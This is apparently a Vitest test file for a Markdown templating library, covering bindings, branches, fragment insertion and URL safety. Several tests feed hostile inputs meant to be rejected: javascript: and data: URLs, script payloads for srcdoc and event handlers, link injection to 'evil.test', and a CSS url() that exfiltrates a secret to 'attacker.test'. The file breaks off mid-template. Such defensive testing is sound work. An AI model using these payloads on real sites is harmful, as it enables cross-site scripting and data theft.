import * as comarkRender from "comark/render"
import { describe, expect, it, vi } from "vitest"

import { renderMarkdownTemplateInternal } from "../src/internal/composition.ts"
import { renderMarkdownTemplate } from "../src/index.ts"

vi.mock("comark/render", async (importOriginal) => {
  const actual = await importOriginal<typeof comarkRender>()
  return { ...actual, renderMarkdown: vi.fn(actual.renderMarkdown) }
})

describe("renderMarkdownTemplate", () => {
  it.each([false, true])("preserves matched undefined dotted paths in insertion order %s", async (reverse) => {
    let reads = 0
    const entries: [string, unknown][] = [
      ["support.customer", { name: undefined }],
      ["support", { customer: { get name() { reads++; return "fallback" } } }],
    ]
    const data = Object.fromEntries(reverse ? entries.reverse() : entries)
    await expect(renderMarkdownTemplate("{{ data.support.customer.name }}", { data }))
      .rejects.toMatchObject({ code: "MARKDOWN_TEMPLATE_R0017" })
    expect(reads).toBe(0)
  })

  it("keeps colliding arrays separate without truncating nested elements", async () => {
    const nested = ["nested", undefined, "kept"]
    const flat = ["flat"]
    const data = { group: { items: nested }, "group.items": flat }
    await expect(renderMarkdownTemplate("{{ data.group.items.0 }} {{ data.group.items.2 }} {{ data.group.items.length }}", { data }))
      .resolves.toBe("flat kept 1")
    expect(nested).toHaveLength(3)
    expect(nested[2]).toBe("kept")
    expect(flat).toEqual(["flat"])
  })

  it.each([false, true])("resolves overlapping scalar paths in insertion order %s", async (reverse) => {
    const entries: [string, string][] = [["support.customer", "Acme"], ["support.customer.name", "Primary"]]
    const data = Object.fromEntries(reverse ? entries.reverse() : entries)
    await expect(renderMarkdownTemplate("{{ data.support.customer }} {{ data.support.customer.name }}", { data }))
      .resolves.toBe("Acme Primary")
    await expect(renderMarkdownTemplate('::if{:value="data.support.customer" eq="Acme"}\n[Customer](){:href="data.support.customer.name"}\n::', { data }))
      .resolves.toBe("[Customer](Primary)")
  })

  it("keeps unused dotted accessors lazy", async () => {
    let reads = 0
    const data = {
      enabled: false,
      "customer.name": "Ada",
      get "customer.unused"() { throw new Error("unused dotted getter") },
      get "other.name"() { throw new Error("unselected dotted getter") },
      get "customer.selected"() { reads++; return "selected" },
    }
    await expect(renderMarkdownTemplate('{{ data.customer.name }} {{ data.customer.selected }} {{ data.customer.selected }}\n\n::if{:condition="data.enabled"}\n{{ data.other.name }}\n::', { data }))
      .resolves.toBe("Ada selected selected")
    expect(reads).toBe(1)
  })

  it("resolves condition guards before comparison getters", async () => {
    let reads = 0
    const data = {
      enabled: false,
      get value() { reads++; return 2 },
      get expected() { reads++; return 2 },
    }
    const template = '::if{:value="data.value" :eq="data.expected" :condition="data.enabled"}\nSelected\n::else\nFallback\n::\n::'
    await expect(renderMarkdownTemplate(template, { data })).resolves.toBe("Fallback")
    expect(reads).toBe(0)
    data.enabled = true
    await expect(renderMarkdownTemplate(template, { data })).resolves.toBe("Selected")
    expect(reads).toBe(2)
  })

  it("excludes non-enumerable data without reading its getters", async () => {
    const data = { name: "Ada" }
    Object.defineProperty(data, "hidden.value", { get() { throw new Error("hidden getter") } })
    Object.defineProperty(data, "token", { value: "secret" })
    await expect(renderMarkdownTemplate("{{ data.name }}", { data })).resolves.toBe("Ada")
    await expect(renderMarkdownTemplate("{{ data.token }}", { data })).rejects.toThrow()
    await expect(renderMarkdownTemplate("{{ data.hidden.value }}", { data })).rejects.toThrow()
  })

  it.each([
    [{ "customer.name": "Ada" }, "{{ data.customer.name }}", "Ada"],
    [{ "support.customer": { tier: "gold" }, "support.customer.name": "Ada" }, "{{ data.support.customer.name }} {{ data.support.customer.tier }}", "Ada gold"],
    [{ "support.customer.name": "Ada", "support.customer": { tier: "gold" } }, "{{ data.support.customer.name }} {{ data.support.customer.tier }}", "Ada gold"],
    [{ "support.customer": "Acme", "support.customer.name": "Ada" }, "{{ data.support.customer.name }}", "Ada"],
    [{ customer: "explicit", "customer.name": "Ada" }, "{{ data.customer }}", "explicit"],
    // eslint-disable-next-line unicorn/no-new-array -- The regression requires sparse holes, not initialized elements.
    [{ items: new Array(3), "items.length": 8 }, "{{ data.items.length }}", "8"],
    // eslint-disable-next-line unicorn/no-new-array -- The regression requires sparse holes, not initialized elements.
    [{ items: new Array(3), "items.0": "first" }, "{{ data.items.0 }} {{ data.items.length }}", "first 3"],
  ])("preserves dotted aliases and explicit data for %j", async (data, template, expected) => {
    await expect(renderMarkdownTemplate(template, { data })).resolves.toBe(expected)
  })

  it("renders scalar data as Markdown text", async () => {
    expect(await renderMarkdownTemplate([
      "Hello {{ data.pullRequest.title }}.",
      "Attempt {{ data.count }} is {{ data.active }}.",
      "{{ data.routes.llm-route.choice }}",
      "{{ data.support.customer.name }}",
    ].join("\n"), {
      data: {
        active: true,
        count: 2,
        pullRequest: { title: "*untrusted* <policy>text</policy>" },
        routes: { "llm-route": { choice: "fast" } },
        support: { customer: { name: "Acme" } },
      },
    })).toBe([
      "Hello \\*untrusted\\* \\<policy>text\\</policy>.",
      "Attempt 2 is true.",
      "fast",
      "Acme",
    ].join("\n"))
  })

  it("renders scalar bindings as complete Markdown link destinations", async () => {
    await expect(renderMarkdownTemplate("[Open recap](){:href=\"data.url\"}", {
      data: { url: "https://prs.onmax.me/recap/2026-07" },
    })).resolves.toBe("[Open recap](https://prs.onmax.me/recap/2026-07)")

    await expect(renderMarkdownTemplate("[Open page](){:href=\"data.page\"}", {
      data: { page: 42 },
    })).resolves.toBe("[Open page](42)")

    await expect(renderMarkdownTemplate("[Open state](){:href=\"data.enabled\"}", {
      data: { enabled: true },
    })).resolves.toBe("[Open state](true)")

    await expect(renderMarkdownTemplate("[Open recap](){:href=\"data.url\"}", {
      data: { url: "/recap/July 2026_(final)?share=team&from=email#top" },
    })).resolves.toBe("[Open recap](/recap/July%202026_%28final%29?share=team&from=email#top)")

    await expect(renderMarkdownTemplate("[Open recap](){:href=\"data.url\"}", {
      data: { url: "https://example.com/recap/July%202026?signature=a%2Fb%3D" },
    })).resolves.toBe("[Open recap](https://example.com/recap/July%202026?signature=a%2Fb%3D)")

    await expect(renderMarkdownTemplate("[Open recap](){:href=\"data.url\"}", {
      data: { url: "https://example.com/?a=1&debug" },
    })).resolves.toBe("[Open recap](https://example.com/?a=1&debug)")

    await expect(renderMarkdownTemplate("[Open recap](){:href=\"data.url\"}", {
      data: { url: "https://example.com/?q=a\\b" },
    })).resolves.toBe("[Open recap](https://example.com/?q=a%5Cb)")

    await expect(renderMarkdownTemplate("[Open recap](){:href=\"data.url\"}", {
      data: { url: "/recap\u00A0" },
    })).resolves.toBe("[Open recap](/recap%C2%A0)")

    await expect(renderMarkdownTemplate("[Open item](){:href=\"data.url\"}", {
      data: { url: "web+demo:/folder\\item" },
    })).resolves.toBe("[Open item](web+demo:/folder%5Citem)")

    await expect(renderMarkdownTemplate("[Open item](){:href=\"data.url\"}", {
      data: { url: "web+demo://host/folder\\item" },
    })).resolves.toBe("[Open item](web+demo://host/folder%5Citem)")

    await expect(renderMarkdownTemplate("[Open recap](){:href=\"data.url\"}", {
      data: { url: "https://example.com/a) [Injected](https://evil.test?q=\"x\"" },
    })).resolves.toBe("[Open recap](https://example.com/a%29%20%5BInjected%5D%28https://evil.test?q=%22x%22)")

    await expect(renderMarkdownTemplate("[Open recap](placeholder \"Monthly recap\"){:href=\"data.url\"}", {
      data: { url: "https://prs.onmax.me/recap/2026-07" },
    })).resolves.toBe("[Open recap](https://prs.onmax.me/recap/2026-07){title=\"Monthly recap\"}")

    await expect(renderMarkdownTemplate("[Open recap](placeholder \"Monthly recap\"){:href=\"data.url\"}", {
      data: { url: "https://prs.onmax.me/recap/2026-07" },
    })).resolves.toBe("[Open recap](https://prs.onmax.me/recap/2026-07){title=\"Monthly recap\"}")
  })

  it("rejects a binding used as a Markdown link destination", async () => {
    const data = { url: "https://prs.onmax.me/recap/2026-09" }
    for (const template of [
      "[Open and share your visual recap]({{ data.url }})",
      "Read [the **monthly** recap]( {{ data.url }} ) today.",
      "[Open recap]({{ data.url }} \"Monthly recap\")",
      "[Open recap]({{ data.url }} \"Monthly \\\"recap\\\"\")",
      "[Open recap]({{ data.url }} 'Monthly \\'recap\\'')",
      "[Open recap]({{ data.url }} (Monthly \\(recap\\)))",
      "[Open \\] recap]({{ data.url }})",
      `[Open recap]({{ data.url }} "Monthly
recap")`,
      `[Open recap]({{ data.url }} 'Monthly
recap')`,
      `[Open recap]({{ data.url }} (Monthly
recap))`,
    ]) {
      await expect(renderMarkdownTemplate(template, { data })).rejects.toMatchObject({
        code: "MARKDOWN_TEMPLATE_R0033",
        message: expect.stringContaining("Use [label](){:href=\"data.url\"}."),
      })
    }

    await expect(renderMarkdownTemplate([
      "::if{:condition=\"data.enabled\"}",
      "[Open recap]({{ data.url }})",
      "::else",
      "No recap.",
      "::",
      "::",
    ].join("\n"), { data: { enabled: false, url: data.url } })).resolves.toBe("No recap.")
  })

  it("keeps bindings beside parentheses and in code as before", async () => {
    const data = { url: "https://prs.onmax.me/recap/2026-09" }
    await expect(renderMarkdownTemplate("See the recap ({{ data.url }}).", { data }))
      .resolves.toBe("See the recap (<https://prs.onmax.me/recap/2026-09>).")
    await expect(renderMarkdownTemplate("Write `[Open]({{ data.url }})` to link.", { data }))
      .resolves.toBe("Write `[Open]({{ data.url }})` to link.")
    await expect(renderMarkdownTemplate("```md\n[Open]({{ data.url }})\n```", { data }))
      .resolves.toBe("```md\n[Open]({{ data.url }})\n```")
  })

  it("rejects unsafe Markdown link destinations", async () => {
    for (const url of [
      "javascript:alert(1)",
      "data:text/html,<script>alert(1)</script>",
      "https://example.com/first\n[Injected](https://evil.test)",
      " https://example.com/recap",
      "https://example.com/recap ",
      "https://example.com/\uD800",
      "https://example.com/%zz",
      "https://example.com/?q=%",
      "https://example.com/a\\b",
      "https://example.com/?x=&#x29;*Injected*",
      "https://example.com/?x=&#65/foo",
      "https://example.com/?x=&copy/foo",
      "https://example.com/?a=1&amp;b=2",
      "http://[::1]/recap",
      "http:[::1]/recap",
      "ftp:/[::1]/recap",
      "//[::1]/recap",
      "///[::1]/recap",
    ]) {
      await expect(renderMarkdownTemplate("[Open recap](){:href=\"data.url\"}", { data: { url } }))
        .rejects.toThrow("must resolve to a safe destination")
    }

    await expect(renderMarkdownTemplate("[Open recap](){:href=\"data.url\"}"))
      .rejects.toThrow("binding \"data.url\" is not defined")
    await expect(renderMarkdownTemplate("[Open recap](){:href=\"data.url\"}", { data: { url: {} } }))
      .rejects.toThrow("must resolve to a scalar value")

    await expect(renderMarkdownTemplate([
      "::if{:condition=\"data.enabled\"}",
      "[Open recap](){:href=\"data.missing\"}",
      "::else",
      "No recap",
      "::\n::",
    ].join("\n"), { data: { enabled: false } })).resolves.toBe("No recap")
  })

  it("prints a whole URL binding as an autolink, and as text inside a link label or authored HTML", async () => {
    const url = "https://app.example.com/reset?token=abc_-def"
    await expect(renderMarkdownTemplate("Reset: {{ data.url }}", { data: { url } }))
      .resolves.toBe("Reset: <https://app.example.com/reset?token=abc_-def>")
    await expect(renderMarkdownTemplate("Write to {{ data.url }}", { data: { url: "mailto:ada_l@example.com" } }))
      .resolves.toBe("Write to <mailto:ada_l@example.com>")
    await expect(renderMarkdownTemplate("[{{ data.url }}](){:href=\"data.url\"}", { data: { url } }))
      .resolves.toBe("[https://app.example.com/reset?token=abc\\_-def](https://app.example.com/reset?token=abc_-def)")
    await expect(renderMarkdownTemplate("[Open **{{ data.url }}**](https://example.com)", { data: { url } }))
      .resolves.toBe("[Open **https://app.example.com/reset?token=abc\\_-def**](https://example.com)")
    await expect(renderMarkdownTemplate("<p>Reset: {{ data.url }}</p>\n\nHi <span>{{ data.url }}</span>", { data: { url } }))
      .resolves.toBe("<p>\n\nReset: <https://app.example.com/reset?token=abc_-def>\n\n</p>\n\nHi <span><https://app.example.com/reset?token=abc_-def></span>")
    for (const value of ["javascript:alert(1)", "https://example.com/a b", "https://example.com/a\\b", "https://example.com/a|b", "web+demo://a_b_", "example.com/a_b_"]) {
      await expect(renderMarkdownTemplate("Go: {{ data.value }}", { data: { value } })).resolves.not.toContain("<")
    }
  })

  it("keeps scalar bindings in other Markdown destinations unchanged", async () => {
    await expect(renderMarkdownTemplate("[Open item](/items/{{ data.id }})", {
      data: { id: "abc" },
    })).resolves.toBe("\\[Open item\\](/items/abc)")

    await expect(renderMarkdownTemplate("![Preview]({{ data.url }})", {
      data: { url: "https://example.com/preview.png" },
    })).resolves.toBe("!\\[Preview\\](<https://example.com/preview.png>)")

    await expect(renderMarkdownTemplate("[Open item][item]\n\n[item]: {{ data.url }}", {
      data: { url: "https://example.com/item" },
    })).resolves.toBe("\\[Open item\\][item]\n\n[item]: <https://example.com/item>")
  })

  it("renders Markdown fragments without recursively evaluating template syntax", async () => {
    const template = [
      "# Review",
      ":insert{:markdown=\"data.sections.body\"}",
      "",
      "Use (<Insert :markdown=\"data.sections.inline\"></Insert>).",
    ].join("\n")

    expect(await renderMarkdownTemplate(template, {
      data: {
        pullRequest: { available: true, repository: "vite-hub/vitehub" },
        sections: {
          body: [
            "## Body",
            "Use **bold** [guidance](https://example.com).",
            "{{ data.pullRequest.repository }}",
            "::if{:condition=\"data.pullRequest.available\"}",
            "Keep this branch literal.",
            "::",
            "@./literal.md",
          ].join("\n"),
          inline: "**raw Markdown**",
        },
      },
    })).toBe([
      "# Review",
      "",
      "## Body",
      "",
      "Use **bold** [guidance](https://example.com).",
      "{{ data.pullRequest.repository }}",
      "",
      "::if{:condition=\"data.pullRequest.available\"}",
      "Keep this branch literal.",
      "::",
      "",
      "@./literal.md",
      "",
      "Use (**raw Markdown**).",
    ].join("\n"))
  })

  it("rejects block Markdown in an inline fragment slot", async () => {
    await expect(renderMarkdownTemplate("Use (<Insert :markdown=\"data.section\"></Insert>).", {
      data: { section: "## Block heading" },
    })).rejects.toThrow("cannot contain block Markdown when used inline")
    await expect(renderMarkdownTemplate("**Prefix** :insert{:markdown=\"data.section\"}", {
      data: { section: "## Block heading" },
    })).rejects.toThrow("cannot contain block Markdown when used inline")
    await expect(renderMarkdownTemplate(":insert{:markdown=\"data.section\"} [suffix](https://example.com)", {
      data: { section: "## Block heading" },
    })).rejects.toThrow("cannot contain block Markdown when used inline")
  })

  it("separates consecutive standalone fragments selected by branches", async () => {
    expect(await renderMarkdownTemplate([
      "::if{:condition=\"data.sections.title\"}",
      ":insert{:markdown=\"data.sections.title\"}",
      "::",
      "::if{:condition=\"data.sections.body\"}",
      ":insert{:markdown=\"data.sections.body\"}",
      "::",
    ].join("\n"), {
      data: {
        sections: {
          body: "## Body\nBody",
          title: "## Title\nTitle",
        },
      },
    })).toBe([
      "## Title",
      "",
      "Title",
      "",
      "## Body",
      "",
      "Body",
    ].join("\n"))
  })

  it("selects bounded if, else-if, and else branches", async () => {
    const template = [
      "::if{:condition=\"data.pullRequest.available\" :value=\"data.pullRequest.draft\" :eq=\"true\"}",
      "Draft",
      "::else-if{:condition=\"data.pullRequest.available\" :value=\"data.pullRequest.kind\" eq=\"review\"}",
      "Review",
      "::else",
      "Missing",
      "::\n::\n::",
    ].join("\n")

    await expect(renderMarkdownTemplate(template, {
      data: { pullRequest: { available: true, draft: false, kind: "review" } },
    })).resolves.toBe("Review")
  })

  it.each([
    ["eq", 3, 3, true], ["eq", 3, "3", false], ["neq", 3, 4, true],
    ["gt", 4, 3, true], ["gt", 3, 3, false], ["gte", 3, 3, true],
    ["lt", 2, 3, true], ["lte", 3, 3, true], ["lte", 4, 3, false],
    ["gt", "b", "a", true], ["gt", "4", 3, false],
    ["neq", undefined, 3, false], ["eq", undefined, undefined, false],
    ["eq", false, false, true], ["eq", 0, 0, true],
  ])("compares %s with %s and %s", async (operator, value, expected, selected) => {
    await expect(renderMarkdownTemplate(`::if{:value="data.value" :${operator}="data.expected"}\nYes\n::else\nNo\n::\n::`, {
      data: { value, expected },
    })).resolves.toBe(selected ? "Yes" : "No")
  })

  it.each([false, 0, "", null, undefined, true, 1, "ready"])("requires both condition and value truthiness for %s", async (value) => {
    const template = '::if{:condition="data.enabled" :value="data.value"}\nYes\n::else\nNo\n::\n::'
    for (const enabled of [false, true]) {
      await expect(renderMarkdownTemplate(template, { data: { enabled, value } }))
        .resolves.toBe(enabled && value ? "Yes" : "No")
    }
  })

  it("requires all comparisons and the optional condition to match", async () => {
    const template = '::if{:condition="data.enabled" :value="data.count" :gte="2" :lt="5"}\nYes\n::else\nNo\n::\n::'
    for (const [enabled, count, expected] of [[true, 3, "Yes"], [false, 3, "No"], [true, 5, "No"]] as const) {
      await expect(renderMarkdownTemplate(template, { data: { enabled, count } })).resolves.toBe(expected)
    }
  })

  it.each([
    '::if{condition="data.trial"}\nTrial\n::',
    '::if{value="data.plan" eq="pro"}\nPro\n::',
    '::if{:condition="data.paid"}\nPaid\n::else-if{condition="data.trial"}\nTrial\n::\n::',
  ])("rejects an unbound condition or value prop: %s", async (template) => {
    await expect(renderMarkdownTemplate(template, { data: { trial: false, paid: false, plan: "free" } }))
      .rejects.toMatchObject({ code: "MARKDOWN_TEMPLATE_R0024", message: expect.stringContaining('Write :') })
  })

  it("renders nested branch chains and the content following them", async () => {
    const template = `::if{:condition="data.enabled"}
Before
::if{:value="data.count" :gt="0"}
Positive
::else
Empty
::
::
After
::else
Disabled
::
::
Outside`
    await expect(renderMarkdownTemplate(template, { data: { enabled: true, count: 1 } }))
      .resolves.toBe("Before\n\nPositive\n\nAfter\n\nOutside")
    await expect(renderMarkdownTemplate(template, { data: { enabled: false } }))
      .resolves.toBe("Disabled\n\nOutside")
  })

  it("selects explicitly closed sibling branch components", async () => {
    const template = `::if{:condition="data.ready"}
Ready
::else-if{:condition="data.waiting"}
Waiting
::
::else
Unavailable
::
::`
    for (const [ready, waiting, expected] of [[true, true, "Ready"], [false, true, "Waiting"], [false, false, "Unavailable"]] as const) {
      await expect(renderMarkdownTemplate(template, { data: { ready, waiting } })).resolves.toBe(expected)
    }
  })

  it("keeps nested inherited properties unavailable to bindings and comparisons", async () => {
    const account = Object.freeze(Object.assign(Object.create({ role: "admin" }), { name: "Acme" }))
    await expect(renderMarkdownTemplate("{{ data.account.name }}", { data: { account } })).resolves.toBe("Acme")
    await expect(renderMarkdownTemplate('::if{:value="data.account.role" eq="admin"}\nAdmin\n::else\nGuest\n::\n::', { data: { account } }))
      .resolves.toBe("Guest")
    await expect(renderMarkdownTemplate("{{ data.account.role }}", { data: { account } })).rejects.toThrow("is not defined")
  })

  it("preserves authored XML-style tags", async () => {
    expect(await renderMarkdownTemplate("<policy>Use {{ data.customer.name }}.</policy>", {
      data: { customer: { name: "Acme" } },
    })).toBe("<policy>Use Acme.</policy>")
  })

  it.each([
    ['A <span title="&amp;copy; &amp;#169;">note</span>.', 'A <span title="&amp;copy; &amp;#169;">note</span>.'],
    ['<div title="&amp;copy; &amp;#169;">\nNote\n</div>', '<div title="&amp;copy; &amp;#169;">\n\nNote\n\n</div>'],
    ['<img src="https://example.com/?a=1&amp;b=2">', '<img src="https://example.com/?a=1&amp;b=2">'],
  ])("preserves literal entity text in HTML attributes: %s", async (template, expected) => {
    await expect(renderMarkdownTemplate(template)).resolves.toBe(expected)
  })

  it("rejects unsafe URLs in authored HTML tags", async () => {
    await expect(renderMarkdownTemplate("[status](<http://[::1]/>)"))
      .resolves.toBe("[status](http://[::1]/)")
    await expect(renderMarkdownTemplate('<a href="https://example.com/a b">Open</a>'))
      .resolves.toContain("https://example.com/a%20b")
    await expect(renderMarkdownTemplate('<a href="https://example.com/?a=1&amp;b=2">Open</a>'))
      .resolves.toContain("https://example.com/?a=1&b=2")
    await expect(renderMarkdownTemplate('<a href="https://example.com/?x=1&copy=2">Open</a>'))
      .resolves.toContain("https://example.com/?x=1&copy=2")
    await expect(renderMarkdownTemplate("<a href='https://example.com/?x=1&copy=2'>Open</a>"))
      .resolves.toContain("https://example.com/?x=1&copy=2")
    await expect(renderMarkdownTemplate('<policy note="x=1&copy=2">Use it.</policy>'))
      .resolves.toBe('<policy note="x=1&amp;copy=2">Use it.</policy>')
    await expect(renderMarkdownTemplate('<a href="https://example.com/?q=&amp;lt;">Open</a>'))
      .rejects.toThrow("must resolve to a safe destination")
    await expect(renderMarkdownTemplate('<a href="javascript:alert(1)">Open</a>'))
      .rejects.toThrow("must resolve to a safe destination")
    await expect(renderMarkdownTemplate('<a href="j&#x61;vascript:alert(1)">Open</a>'))
      .rejects.toThrow("must resolve to a safe destination")
    await expect(renderMarkdownTemplate('<a href="javascript&colon;alert(1)">Open</a>'))
      .rejects.toThrow("must resolve to a safe destination")
    await expect(renderMarkdownTemplate('<img src="data:text/html,<script>alert(1)</script>">'))
      .rejects.toThrow("must resolve to a safe destination")
    await expect(renderMarkdownTemplate('<img href="javascript:alert(1)">'))
      .resolves.toContain('href="javascript:alert(1)"')
    await expect(renderMarkdownTemplate('<object data="data:text/html,<script>alert(1)</script>"></object>'))
      .rejects.toThrow("must resolve to a safe destination")
    await expect(renderMarkdownTemplate('<a xlink:href="javascript:alert(1)">Open</a>'))
      .rejects.toThrow("must resolve to a safe destination")
    await expect(renderMarkdownTemplate('<svg><image href="javascript:alert(1)"></image></svg>'))
      .rejects.toThrow("must resolve to a safe destination")
    await expect(renderMarkdownTemplate('<svg><image xlink:href="javascript:alert(1)"></image></svg>'))
      .rejects.toThrow("must resolve to a safe destination")
    await expect(renderMarkdownTemplate('<svg><use href="data:text/html,<script>alert(1)</script>"></use></svg>'))
      .rejects.toThrow("must resolve to a safe destination")
    await expect(renderMarkdownTemplate('<script src="javascript:alert(1)"></script>'))
      .rejects.toThrow("must resolve to a safe destination")
  })

  it("rejects data bindings for the HTML srcdoc sink", async () => {
    await expect(renderMarkdownTemplate('<iframe :srcdoc="data.payload"></iframe>', {
      data: { payload: "<script>globalThis.compromised = true</script>" },
    })).rejects.toMatchObject({ code: "MARKDOWN_TEMPLATE_R0030" })
    await expect(renderMarkdownTemplate('<div :style="data.css">Content</div>', {
      data: { css: "background:url(https://attacker.test/collect?secret=1)" },
    })).rejects.toThrow("cannot target a style attribute")
    await expect(renderMarkdownTemplate('<div style="color: red">Content</div>')).resolves.toContain('style="color: red"')
  })

  it.each([
    [':onerror="data.missing" :srcdoc="data.value"', "MARKDOWN_TEMPLATE_R0031", "MARKDOWN_TEMPLATE_R0017"],
    [':onerror="data.value" :srcdoc="data.value"', "MARKDOWN_TEMPLATE_R0031", "MARKDOWN_TEMPLATE_R0030"],
    [':style="data.missing" :srcdoc="data.value"', "MARKDOWN_TEMPLATE_R0017", "MARKDOWN_TEMPLATE_R0017"],
    [':style="data.value" :srcdoc="data.value"', "MARKDOWN_TEMPLATE_R0030", "MARKDOWN_TEMPLATE_R0030"],
    [':style="data.value" src="javascript:alert(1)"', "MARKDOWN_TEMPLATE_R0032", "MARKDOWN_TEMPLATE_R0032"],
    ['src="javascript:alert(1)"', "MARKDOWN_TEMPLATE_R0013", "MARKDOWN_TEMPLATE_R0013"],
  ])("preserves image and generic HTML diagnostic precedence for %s", async (attrs, imageCode, htmlCode) => {
    for (const [tag, code] of [["img", imageCode], ["iframe", htmlCode]]) {
      await expect(renderMarkdownTemplate(`<${tag} ${attrs}>\n{{ data.missingChild }}\n</${tag}>`, {
        data: { value: "value" },
        plugins: [{
          name: "reject-block-child-parsing",
          pre: ({ markdown }) => {
            if (markdown.trim() === "{{ data.missingChild }}") throw new Error("Invalid block child")
          },
        }],
      })).rejects.toMatchObject({ code })
    }
  })

  it.each([
    { tag: "svg", svg: undefined },
    { tag: "foreignObject", svg: true },
    { tag: "img", svg: undefined },
    { tag: "img", svg: true },
  ])("restores SVG context after an awaited $tag child rejects in SVG context $svg", async ({ tag, svg }) => {
    const { renderMarkdown: render } = await vi.importActual<typeof comarkRender>("comark/render")
    vi.mocked(comarkRender.renderMarkdown).mockImplementationOnce((document, options) => render({
      ...document,
      nodes: [["recover", {}, ...document.nodes]],
    }, {
      ...options,
      components: {
        ...options?.components,
        Recover: async (node, state) => {
          state.applyContext({ svg })
          await expect(state.flow(node, state)).rejects.toMatchObject({ code: "MARKDOWN_TEMPLATE_R0020" })
          expect(state.context.svg).toBe(svg)
          const sibling = state.one(["img", { href: "javascript:alert(1)", $: { html: 1 } }], state)
          if (svg) {
            await expect(sibling).rejects.toMatchObject({ code: "MARKDOWN_TEMPLATE_R0013" })
            return "Recovered in SVG"
          }
          return await sibling
        },
      },
    }))
    const result = await renderMarkdownTemplate("Authored node supplied by a parser plugin", {
      data: { fragment: false },
      plugins: [{
        name: "authored-node-with-rejecting-child",
        post: ({ tree }) => {
          tree.nodes = [[tag, { $: { html: 1 } }, ["insert", { ":markdown": "data.fragment" }]]]
        },
      }],
    })
    expect(result).toBe(svg ? "Recovered in SVG" : '<img href="javascript:alert(1)">')
  })

  it("rejects data bindings for HTML event-handler attributes", async () => {
    await expect(renderMarkdownTemplate('<img :onerror="data.handler">', {
      data: { handler: "globalThis.compromised = true" },
    })).rejects.toMatchObject({ code: "MARKDOWN_TEMPLATE_R0031" })
    await expect(renderMarkdownTemplate('<div :ONCLICK="data.handler"></div>', {
      data: { handler: "globalThis.compromised = true" },
    })).rejects.toMatchObject({ code: "MARKDOWN_TEMPLATE_R0031" })
    await expect(renderMarkdownTemplate('<div :onbeforeunload="data.handler"></div>', {
      data: { handler: "globalThis.compromised = true" },
    })).rejects.toMatchObject({ code: "MARKDOWN_TEMPLATE_R0031" })
    await expect(renderMarkdownTemplate('<div :onanimationstart="data.handler"></div>', {
      data: { handler: "globalThis.compromised = true" },
    })).rejects.toMatchObject({ code: "MARKDOWN_TEMPLATE_R0031" })
    await expect(renderMarkdownTemplate('<div :data-onclick="data.handler"></div>', {
      data: { handler: "literal" },
    })).resolves.toContain('data-onclick="literal"')
    await expect(renderMarkdownTemplate('<div :once="data.handler"></div>', {
      data: { handler: "literal" },
    })).resolves.toContain('once="literal"')
    await expect(renderMarkdownTemplate('[link](https://example.com){:onerror="data.handler"}', {
      data: { handler: "globalThis.compromised = true" },
    })).rejects.toMatchObject({ code: "MARKDOWN_TEMPLATE_R0031" })
    await expect(renderMarkdownTemplate('![image](https://example.com/image.png){:onerror="data.handler"}', {
      data: { handler: "globalThis.compromised = true" },
    })).rejects.toMatchObject({ code: "MARKDOWN_TEMPLATE_R0031" })
  })

  it("rejects bound CSS values while preserving authored styles", async () => {
    await expect(renderMarkdownTemplate('<div :style="data.css">Content</div>', {
      data: { css: "background:url(https://attacker.test/collect?secret=1)" },
    })).rejects.toThrow("cannot target a style attribute")
    await expect(renderMarkdownTemplate('<div style="color: red">Content</div>'))
      .resolves.toContain('style="color: red"')
    await expect(renderMarkdownTemplate('[Open](){:href="data.url" :style="data.css"}', {
      data: { url: "https://example.com", css: "color: red" },
    })).rejects.toThrow("cannot target a style attribute")
  })

  it("preserves URL-like attributes on custom tags", async () => {
    await expect(renderMarkdownTemplate('<policy action="review now">Use it.</policy>'))
      .resolves.toBe('<policy action="review now">Use it.</policy>')
  })

  it("validates normalized SVG image URLs through nested SVG elements", async () => {
    for (const attribute of ["href", "xlink:href"]) {
      await expect(renderMarkdownTemplate(`<svg><g><g><image ${attribute}="javascript:alert(1)"></image></g></g></svg>`))
        .rejects.toThrow("must resolve to a safe destination")
      await expect(renderMarkdownTemplate(`<svg><g><image :${attribute}="data.url"></image></g></svg>`, { data: { url: "https://example.com/a b" } }))
        .resolves.toContain(`${attribute}="https://example.com/a%20b"`)
      await expect(renderMarkdownTemplate(`<svg><g><image ${attribute}="https://example.com/a b"></image></g></svg>`))
        .resolves.toContain(`${attribute}="https://example.com/a%20b"`)
      await expect(renderMarkdownTemplate(`<svg><g></g></svg><img ${attribute}="javascript:alert(1)">`))
        .resolves.toContain(`${attribute}="javascript:alert(1)"`)
      await expect(renderMarkdownTemplate(`<svg><foreignObject><img ${attribute}="javascript:alert(1)"></foreignObject></svg>`))
        .resolves.toContain(`${attribute}="javascript:alert(1)"`)
    }
  })

  it("renders scalar bindings in quoted XML attributes", async () => {
    expect(await renderMarkdownTemplate("<policy :audience=\"data.audience\" :tone=\"data.tone\">Use it.</policy>", {
      data: {
        audience: "A \"technical\" & safe audience",
        tone: "reviewer's <direct> tone",
      },
    })).toBe("<policy audience=\"A &quot;technical&quot; &amp; safe audience\" tone=\"reviewer's &lt;direct&gt; tone\">Use it.</policy>")

    await expect(renderMarkdownTemplate("<policy :audience=\"data.audience\">Use it.</policy>"))
      .rejects.toThrow("binding \"data.audience\" is not defined")
  })

  it("only renders tag attribute bindings in the selected branch", async () => {
    await expect(renderMarkdownTemplate([
      "::if{:condition=\"data.enabled\"}",
      "<policy :audience=\"data.missing\">Hidden</policy>",
      "::else",
      "Visible",
      "::\n::",
    ].join("\n"), {
      data: { enabled: false },
    })).resolves.toBe("Visible")
  })

  it("composes the full template language inside multiline XML blocks", async () => {
    expect(await renderMarkdownTemplate([
      "<policy>",
      "Use {{ data.customer.name }}.",
      "::if{:condition=\"data.enabled\"}",
      ":insert{:markdown=\"data.section\"}",
      "@./detail.md",
      "::",
      "</policy>",
    ].join("\n"), {
      data: {
        customer: { name: "Acme" },
        enabled: true,
        section: "**Trusted** guidance.",
      },
    })).toBe([
      "<policy>",
      "",
      "Use Acme.",
      "",
      "**Trusted** guidance.",
      "",
      "@./detail.md",
      "",
      "</policy>",
    ].join("\n"))
  })

  it("keeps bindings, fragments, branches, and imports literal in code", async () => {
    const template = [
      "`{{ data.name }}`",
      "``:insert{:markdown=\"data.section\"}``",
      "```md",
      "{{ data.name }}",
      ":insert{:markdown=\"data.section\"}",
      "::if{:condition=\"data.enabled\"}",
      "@./ignored.md",
      "::",
      "<policy :audience=\"data.name\">literal</policy>",
      "```",
      "",
      "    {{ data.name }}",
      "    :insert{:markdown=\"data.section\"}",
      "    ::if{:condition=\"data.enabled\"}",
      "    @./ignored.md",
      "    ::",
      "",
